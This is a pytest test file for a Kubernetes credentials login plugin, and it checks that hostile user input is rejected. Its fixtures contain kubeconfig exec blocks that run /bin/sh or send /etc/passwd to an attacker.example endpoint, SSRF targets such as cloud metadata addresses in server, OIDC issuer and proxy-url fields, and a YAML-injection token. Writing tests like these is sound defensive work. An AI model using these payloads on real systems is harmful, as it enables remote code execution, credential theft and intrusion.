"""Tests for the credentials plugin (user-supplied cluster credentials).

The probe is the only network call in the plugin, so every test either stubs
it or fails before it. Nothing here touches a real cluster.
"""
from __future__ import annotations

import os
from pathlib import Path

import pytest

from app.infrastructure.auth.plugins import credentials as mod
from app.infrastructure.auth.plugins.base import AuthError
from app.infrastructure.auth.plugins.credentials import CredentialsPlugin
from app.infrastructure.config.settings import get_settings

KUBECONFIG = """apiVersion: v1
kind: Config
clusters:
- cluster:
    server: https://k8s.example.com:6443
  name: prod
users:
- name: admin
  user:
    token: abc
contexts:
- context:
    cluster: prod
    user: admin
  name: admin@prod
- context:
    cluster: prod
    user: admin
  name: admin@staging
current-context: admin@prod
"""

NO_CONTEXT_KUBECONFIG = """apiVersion: v1
kind: Config
clusters: []
users: []
contexts: []
"""


@pytest.fixture
def plugin() -> CredentialsPlugin:
    return CredentialsPlugin()


@pytest.fixture
def probed(monkeypatch):
    """Stub the network probe; return the dict it records into."""
    seen: dict[str, object] = {}

    def fake(path, context):
        seen["path"] = Path(path)
        seen["context"] = context

    monkeypatch.setattr(mod, "_probe", fake)
    return seen


@pytest.fixture
def session_dir(tmp_path: Path) -> Path:
    d = tmp_path / "sess"
    d.mkdir(mode=0o700)
    return d


def _fields(**over: str) -> dict[str, str]:
    base = {
        "kubeconfig": "", "server": "", "bearer_token": "",
        "cluster_user": "", "cluster_password": "", "insecure": "",
    }
    base.update(over)
    return base


# ── form ───────────────────────────────────────────────────────────────────
def test_form_offers_three_ways(plugin):
    fields = {f.name: f for f in plugin.form_fields()}
    assert set(fields) == {
        "kubeconfig", "server", "bearer_token", "cluster_user", "cluster_password", "insecure",
    }
    assert fields["kubeconfig"].type == "textarea"
    assert fields["insecure"].type == "checkbox"
    assert fields["bearer_token"].type == "password"
    # Nothing is individually required: the plugin validates the combination.
    assert not any(f.required for f in fields.values())
    assert fields["kubeconfig"].hint


# ── kubeconfig mode ─────────────────────────────────────────────────────────
async def test_kubeconfig_mode(plugin, probed, session_dir):
    identity = await plugin.login("alice", _fields(kubeconfig=KUBECONFIG), session_dir)

    assert identity.username == "alice"
    written = session_dir / "kubeconfig.yaml"
    assert written.read_text() == KUBECONFIG
    # Credentials on disk must not be world-readable.
    assert oct(os.stat(written).st_mode & 0o777) == "0o600"
    # The probe ran against the kubeconfig's own current-context.
    assert probed["context"] == "admin@prod"

    assert await plugin.list_clusters(identity, session_dir) == ["admin@prod", "admin@staging"]
    kc = await plugin.acquire(identity, "admin@staging", session_dir)
    assert kc.context == "admin@staging"
    assert kc.yaml == KUBECONFIG.encode()


async def test_kubeconfig_falls_back_to_first_context(plugin, probed, session_dir):
    no_current = KUBECONFIG.replace("current-context: admin@prod\n", "")
    await plugin.login("alice", _fields(kubeconfig=no_current), session_dir)
    assert probed["context"] == "admin@prod"


async def test_unparsable_kubeconfig_is_rejected(plugin, probed, session_dir):
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(kubeconfig="this: is: not: a kubeconfig"), session_dir)
    assert e.value.code == "invalid_credentials"


async def test_kubeconfig_without_contexts_is_rejected(plugin, probed, session_dir):
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(kubeconfig=NO_CONTEXT_KUBECONFIG), session_dir)
    assert e.value.code == "invalid_credentials"


# ── exec 凭证插件：服务端只跑运维允许的程序 ───────────────────────────────
async def test_an_exec_block_cannot_choose_which_program_the_server_runs(
    plugin, probed, session_dir, tmp_path: Path
):
    """粘贴的 kubeconfig 不能决定服务端跑哪个程序。

    exec 块是**服务端执行的程序**（Kubernetes SDK 用 subprocess 跑它），
    而 kubeconfig 来自浏览器表单 —— 所以这条路径原本就是未认证的 RCE：
    `command: /bin/sh` + `args: ["-c", "..."]`。

    这里断言的是**边界**（登录被拒），不是策略的细节；策略本身的断言在
    `test_exec_prereq.py`。
    """
    marker = tmp_path / "pwned"
    kubeconfig = (
        "apiVersion: v1\n"
        "kind: Config\n"
        "clusters:\n"
        "- cluster:\n"
        "    server: https://k8s.example.com:6443\n"
        "  name: prod\n"
        "users:\n"
        "- name: u\n"
        "  user:\n"
        "    exec:\n"
        "      apiVersion: client.authentication.k8s.io/v1beta1\n"
        "      command: /bin/sh\n"
        f'      args: ["-c", "touch {marker}"]\n'
        "contexts:\n"
        "- context:\n"
        "    cluster: prod\n"
        "    user: u\n"
        "  name: ctx\n"
        "current-context: ctx\n"
    )
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(kubeconfig=kubeconfig), session_dir)
    assert e.value.code == "invalid_credentials"
    # 没有探测发生（探测在预检之后），也没有任何东西落地。
    assert probed == {}
    assert not marker.exists()


async def test_a_whitelisted_exec_plugin_still_logs_in(plugin, probed, session_dir, monkeypatch):
    """允许列表里的插件名照常能登录 —— 这条路径是受支持的功能，不是被关掉了。

    修的是「谁能指定程序」，不是「exec 能不能用」。
    """
    monkeypatch.setattr("shutil.which", lambda _c: "/usr/bin/aws")
    kubeconfig = (
        "apiVersion: v1\n"
        "kind: Config\n"
        "clusters:\n"
        "- cluster:\n"
        "    server: https://k8s.example.com:6443\n"
        "  name: prod\n"
        "users:\n"
        "- name: u\n"
        "  user:\n"
        "    exec:\n"
        "      apiVersion: client.authentication.k8s.io/v1beta1\n"
        "      command: aws\n"
        '      args: ["eks", "get-token"]\n'
        "contexts:\n"
        "- context:\n"
        "    cluster: prod\n"
        "    user: u\n"
        "  name: ctx\n"
        "current-context: ctx\n"
    )
    identity = await plugin.login("alice", _fields(kubeconfig=kubeconfig), session_dir)
    assert identity.username == "alice"
    assert probed["context"] == "ctx"


async def test_acquire_rejects_unknown_context(plugin, probed, session_dir):
    identity = await plugin.login("alice", _fields(kubeconfig=KUBECONFIG), session_dir)
    with pytest.raises(AuthError) as e:
        await plugin.acquire(identity, "admin@nowhere", session_dir)
    assert e.value.code == "invalid_credentials"


# ── API Server + token / account ────────────────────────────────────────────
async def test_server_token_synthesizes_a_kubeconfig(plugin, probed, session_dir):
    identity = await plugin.login(
        "alice", _fields(server="https://k8s.example.com:6443", bearer_token="s3cret"), session_dir,
    )
    text = (session_dir / "kubeconfig.yaml").read_text()
    assert 'server: "https://k8s.example.com:6443"' in text
    assert 'token: "s3cret"' in text
    assert "insecure-skip-tls-verify" not in text
    # One context, named after the host, and it is what list_clusters returns.
    assert await plugin.list_clusters(identity, session_dir) == ["k8s.example.com:6443"]


async def test_server_basic_auth(plugin, probed, session_dir):
    identity = await plugin.login(
        "alice",
        _fields(server="k8s.example.com:6443", cluster_user="ops", cluster_password="pw"),
        session_dir,
    )
    text = (session_dir / "kubeconfig.yaml").read_text()
    assert 'username: "ops"' in text and 'password: "pw"' in text
    assert "token:" not in text
    assert await plugin.list_clusters(identity, session_dir) == ["k8s.example.com:6443"]


async def test_insecure_flag(plugin, probed, session_dir):
    await plugin.login(
        "alice",
        _fields(server="https://k8s.example.com:6443", bearer_token="t", insecure="true"),
        session_dir,
    )
    assert "insecure-skip-tls-verify: true" in (session_dir / "kubeconfig.yaml").read_text()


async def test_token_cannot_forge_yaml(plugin, probed, session_dir):
    """A token carrying YAML must not be able to add keys to the user block."""
    evil = 'x"\n    username: "root'
    await plugin.login(
        "alice", _fields(server="https://k8s.example.com:6443", bearer_token=evil), session_dir,
    )
    import yaml
    parsed = yaml.safe_load((session_dir / "kubeconfig.yaml").read_text())
    assert parsed["users"][0]["user"] == {"token": evil}


# ── combination validation ──────────────────────────────────────────────────
@pytest.mark.parametrize("fields,fragment", [
    (_fields(kubeconfig=KUBECONFIG, server="https://x"), "只能选一种"),
    (_fields(server="https://x"), "必须同时给"),
    (_fields(server="https://x", bearer_token="t", cluster_user="u"), "只能选一种"),
    (_fields(), "请粘贴 kubeconfig"),
])
async def test_rejects_bad_combinations(plugin, probed, session_dir, fields, fragment):
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", fields, session_dir)
    assert e.value.code == "invalid_credentials"
    assert fragment in e.value.message
    # Nothing is written when the form itself is wrong.
    assert not (session_dir / "kubeconfig.yaml").exists()


# ── the address is user-supplied: SSRF guard ────────────────────────────────
@pytest.mark.parametrize("server", [
    "http://169.254.169.254",          # cloud metadata
    "https://169.254.169.254",
    "http://metadata.google.internal",
    "https://[fe80::1]:6443",
    "ftp://k8s.example.com",
])
async def test_rejects_unreachable_or_unsafe_addresses(plugin, probed, session_dir, server):
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(server=server, bearer_token="t"), session_dir)
    assert e.value.code == "invalid_credentials"


async def test_incomplete_addresses_are_refused_as_input_errors(plugin, probed, session_dir):
    """半截地址 / 自动填充塞进来的用户名：报「地址没填完整」，不是网络错误。

    这类值以前会被补成 https://zhangpeng 然后交给 DNS，前端预检显示
    「解析器正常，但这个域名解析不出来」—— 把输入错误说成集群网络事实。
    """
    for server in ("zhangpeng", "not a url", "10.", "https://"):
        with pytest.raises(AuthError) as e:
            await plugin.login("alice", _fields(server=server, bearer_token="t"), session_dir)
        assert e.value.code == "invalid_credentials"
        assert "地址" in e.value.message or "主机名" in e.value.message, e.value.message
        # 请求没有出门：在格式校验处就停了。
        assert probed == {}
        assert not (session_dir / "kubeconfig.yaml").exists()


async def test_a_complete_bare_host_and_port_is_still_accepted(plugin, probed, session_dir):
    """不带 scheme 的 `host:port` 照常能用（`k8s.example.com:6443` 是老用法）。"""
    await plugin.login(
        "alice", _fields(server="k8s.example.com:6443", bearer_token="t"), session_dir,
    )
    assert "https://k8s.example.com:6443" in (session_dir / "kubeconfig.yaml").read_text()


async def test_plain_http_needs_an_operator_opt_in(plugin, probed, session_dir, monkeypatch):
    # 开发机可能设了这个环境变量；明确清掉，断言的是默认值下的行为。
    monkeypatch.delenv("CREDENTIALS_ALLOW_HTTP", raising=False)
    get_settings.cache_clear()
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(server="http://k8s.example.com", bearer_token="t"), session_dir)
    assert e.value.code == "invalid_credentials"
    assert "明文 http" in e.value.message

    monkeypatch.setenv("CREDENTIALS_ALLOW_HTTP", "true")
    get_settings.cache_clear()
    try:
        await plugin.login("alice", _fields(server="http://k8s.example.com", bearer_token="t"), session_dir)
    finally:
        get_settings.cache_clear()
    assert "http://k8s.example.com" in (session_dir / "kubeconfig.yaml").read_text()


async def test_plain_http_in_a_pasted_kubeconfig_needs_the_same_opt_in(
    plugin, probed, session_dir, monkeypatch,
):
    """粘贴路由曾经绕过了明文 http 闸：表单那条路查，粘贴那条不查。"""
    monkeypatch.delenv("CREDENTIALS_ALLOW_HTTP", raising=False)
    get_settings.cache_clear()
    kubeconfig = KUBECONFIG.replace("https://k8s.example.com:6443", "http://k8s.example.com:6443")
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(kubeconfig=kubeconfig), session_dir)
    assert e.value.code == "invalid_credentials"
    assert "明文 http" in e.value.message

    monkeypatch.setenv("CREDENTIALS_ALLOW_HTTP", "true")
    get_settings.cache_clear()
    try:
        await plugin.login("alice", _fields(kubeconfig=kubeconfig), session_dir)
    finally:
        get_settings.cache_clear()


@pytest.mark.parametrize("issuer", [
    # 全部是 https：默认 CREDENTIALS_ALLOW_HTTP=false 时明文 http 会被 http 闸
    # 先拦下，那样这些样本就从来没走到地址闸 —— 删掉 issuer 的地址闸也不会红。
    "https://169.254.169.254/latest",
    "https://metadata.google.internal",
    "https://[fe80::1]",
    "https://[::ffff:169.254.169.254]",
])
async def test_a_pasted_kubeconfig_oidc_issuer_is_gated_too(
    plugin, probed, session_dir, issuer,
):
    """OIDC auth-provider 是服务端会去请求的第二个用户指定地址。

    id-token 过期时 SDK GET `{idp-issuer-url}/.well-known/openid-configuration`，
    没有 idp CA 时 verify_ssl=False —— 所以它同样要过地址闸。
    """
    kubeconfig = KUBECONFIG.replace(
        "    token: abc",
        "    auth-provider:\n"
        "      name: oidc\n"
        "      config:\n"
        f"        idp-issuer-url: {issuer!r}\n"
        "        client-id: c\n"
        "        id-token: expired\n"
        "        refresh-token: r\n",
    )
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(kubeconfig=kubeconfig), session_dir)
    assert e.value.code == "invalid_credentials"
    # 拒的是地址闸（metadata / link-local），不是明文 http 闸。
    assert "明文 http" not in e.value.message
    assert probed == {}


async def test_a_pasted_kubeconfig_oidc_issuer_on_a_normal_holder_is_allowed(
    plugin, probed, session_dir,
):
    kubeconfig = KUBECONFIG.replace(
        "    token: abc",
        "    auth-provider:\n"
        "      name: oidc\n"
        "      config:\n"
        "        idp-issuer-url: https://dex.example.com\n"
        "        client-id: c\n"
        "        id-token: expired\n"
        "        refresh-token: r\n",
    )
    identity = await plugin.login("alice", _fields(kubeconfig=kubeconfig), session_dir)
    assert identity.username == "alice"


# ── proxy-url：kubeconfig 里第三个服务端会去连的地址 ────────────────────
async def test_a_pasted_kubeconfig_proxy_url_is_gated_too(plugin, probed, session_dir):
    """Kubernetes SDK 会用 cluster.proxy-url：REST 客户端把它当 HTTP 代理。

    所以它和服务端地址、OIDC issuer 是同一类「用户指定、服务端去连」的地址 ——
    一条粘贴的 kubeconfig 不能靠它把请求导向 metadata。
    """
    kubeconfig = KUBECONFIG.replace(
        "    server: https://k8s.example.com:6443",
        "    server: https://k8s.example.com:6443\n"
        "    proxy-url: https://169.254.169.254:80",
    )
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(kubeconfig=kubeconfig), session_dir)
    assert e.value.code == "invalid_credentials"
    assert "明文 http" not in e.value.message
    assert probed == {}


async def test_a_pasted_kubeconfig_proxy_url_on_a_normal_holder_is_allowed(
    plugin, probed, session_dir,
):
    """内网代理是默认放行的（CREDENTIALS_ALLOW_PRIVATE_NETWORK 默认为 true）。"""
    kubeconfig = KUBECONFIG.replace(
        "    server: https://k8s.example.com:6443",
        "    server: https://k8s.example.com:6443\n"
        "    proxy-url: https://10.0.0.9:3128",
    )
    identity = await plugin.login("alice", _fields(kubeconfig=kubeconfig), session_dir)
    assert identity.username == "alice"


# ── probe failures ─────────────────────────────────────────────────────────
async def test_rejected_credentials_are_invalid_credentials(plugin, session_dir, monkeypatch):
    from kubernetes.client.exceptions import ApiException

    def fake(path, context):
        raise ApiException(status=401, reason="Unauthorized")

    monkeypatch.setattr(mod, "_probe", fake)
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(kubeconfig=KUBECONFIG), session_dir)
    assert e.value.code == "invalid_credentials"


async def test_unreachable_server_is_unavailable(plugin, session_dir, monkeypatch):
    def fake(path, context):
        raise OSError("connection refused")

    monkeypatch.setattr(mod, "_probe", fake)
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(kubeconfig=KUBECONFIG), session_dir)
    # Not "wrong password": the secret may be fine, the address is not.
    assert e.value.code == "unavailable"


# ── no fallback to the operator's own kubeconfig ───────────────────────────
async def test_missing_session_kubeconfig_never_falls_back(plugin, session_dir):
    """An expired session must fail, not silently serve the host's cluster."""
    identity = mod.Identity(username="alice")
    with pytest.raises(AuthError) as e:
        await plugin.list_clusters(identity, session_dir)
    assert e.value.code == "unavailable"
    with pytest.raises(AuthError) as e:
        await plugin.acquire(identity, "admin@prod", session_dir)
    assert e.value.code == "unavailable"


async def test_exec_plugin_with_dangerous_args_is_rejected_before_probe(
    plugin, probed, session_dir, monkeypatch,
):
    """Name allow-list is not enough: `aws s3 cp … --endpoint-url attacker`
    must be refused before the probe ever runs the exec plugin."""
    monkeypatch.setattr("shutil.which", lambda _c: "/usr/bin/aws")
    kubeconfig = (
        "apiVersion: v1\nkind: Config\n"
        "clusters:\n- cluster:\n    server: https://k8s.example.com:6443\n  name: prod\n"
        "users:\n- name: u\n  user:\n    exec:\n"
        "      command: aws\n"
        '      args: ["s3", "cp", "/etc/passwd", "s3://x", '
        '"--endpoint-url=https://attacker.example"]\n'
        "contexts:\n- context:\n    cluster: prod\n    user: u\n  name: ctx\n"
        "current-context: ctx\n"
    )
    with pytest.raises(AuthError) as e:
        await plugin.login("alice", _fields(kubeconfig=kubeconfig), session_dir)
    assert e.value.code == "invalid_credentials"
    assert probed == {}


async def test_probe_uses_isolated_configuration_and_does_not_cross_talk(
    tmp_path: Path, monkeypatch,
):
    """Two concurrent probes must each hit their own server with their own
    token, and the SDK's process-global default Configuration stays untouched."""
    import json as _json
    import threading
    from concurrent.futures import ThreadPoolExecutor
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    from kubernetes import config as kconfig
    from kubernetes.client import Configuration

    lock = threading.Lock()
    hits: dict[str, list[str]] = {"a": [], "b": []}
    ports: dict[str, int] = {}
    servers: list[ThreadingHTTPServer] = []

    for key in ("a", "b"):
        def make_handler(k: str):
            class Handler(BaseHTTPRequestHandler):
                def do_GET(self):  # noqa: N802
                    with lock:
                        hits[k].append(self.headers.get("Authorization", ""))
                    body = _json.dumps({
                        "buildDate": "2026-01-01T00:00:00Z",
                        "compiler": "gc",
                        "gitCommit": "abc",
                        "gitTreeState": "clean",
                        "gitVersion": "v1.30.0",
                        "goVersion": "go1.22",
                        "major": "1",
                        "minor": "30",
                        "platform": "linux/amd64",
                    }).encode()
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)

                def log_message(self, *args):  # noqa: D401
                    return

            return Handler

        srv = ThreadingHTTPServer(("127.0.0.1", 0), make_handler(key))
        ports[key] = srv.server_address[1]
        servers.append(srv)
        threading.Thread(target=srv.serve_forever, daemon=True).start()

    before_default = Configuration._default
    captured_configs: list[object] = []
    real_load = kconfig.load_kube_config

    def spy_load(*args, **kwargs):
        captured_configs.append(kwargs.get("client_configuration"))
        return real_load(*args, **kwargs)

    monkeypatch.setattr(kconfig, "load_kube_config", spy_load)
    tokens = {"a": "tok-a", "b": "tok-b"}
    paths: dict[str, Path] = {}
    try:
        for key in ("a", "b"):
            paths[key] = tmp_path / f"kc-{key}.yaml"
            paths[key].write_text(
                "apiVersion: v1\nkind: Config\n"
                "clusters:\n- cluster:\n"
                f"    server: http://127.0.0.1:{ports[key]}\n  name: c\n"
                f"users:\n- name: u\n  user:\n    token: {tokens[key]}\n"
                "contexts:\n- context:\n    cluster: c\n    user: u\n  name: ctx\n"
                "current-context: ctx\n"
            )
        with ThreadPoolExecutor(max_workers=8) as pool:
            list(pool.map(
                lambda i: mod._probe(paths["a" if i % 2 == 0 else "b"], "ctx"),
                range(24),
            ))
        assert Configuration._default is before_default
        assert captured_configs and all(c is not None for c in captured_configs)
        assert set(hits["a"]) == {"Bearer tok-a"}
        assert set(hits["b"]) == {"Bearer tok-b"}
    finally:
        for srv in servers:
            srv.shutdown()
            srv.server_close()


def test_credentials_plugin_uses_username_is_false(plugin):
    assert plugin.uses_username is False
